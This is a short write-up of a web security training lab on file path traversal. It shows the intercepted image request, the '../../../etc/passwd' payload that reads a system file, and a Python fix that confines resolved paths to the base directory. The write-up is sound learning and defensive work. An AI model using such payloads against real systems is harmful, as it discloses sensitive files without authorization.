# Path Traversal — Simple Case

**Difficulty:** Apprentice
**Lab:** [File path traversal, simple case](https://portswigger.net/web-security/file-path-traversal/lab-simple)

## Goal
Retrieve the contents of `/etc/passwd` via the product image endpoint.

## Vulnerability
The `filename` parameter is passed directly to the filesystem without normalization or validation. The app reads files from a fixed directory but doesn't check that the resolved path stays inside it.

## Exploit
Intercepted the image request in Burp Suite:

GET /image?filename=44.jpg HTTP/2
Host: <lab-id>.web-security-academy.net

Changed `filename` to:

../../../etc/passwd

The server resolved `/var/www/images/../../../etc/passwd` to `/etc/passwd` and returned it in the response body.

**Why it worked:** no path canonicalization, no prefix check after resolution.

## Fix
Resolve the path and verify it stays inside the intended directory:

```python
base = os.path.realpath("/var/www/images")
target = os.path.realpath(os.path.join(base, filename))

if not target.startswith(base + os.sep):
    abort(403)
```

## Takeaway
Browsers normalize `../` in URLs, so this payload only works through a proxy like Burp. Test raw requests, not the address bar.
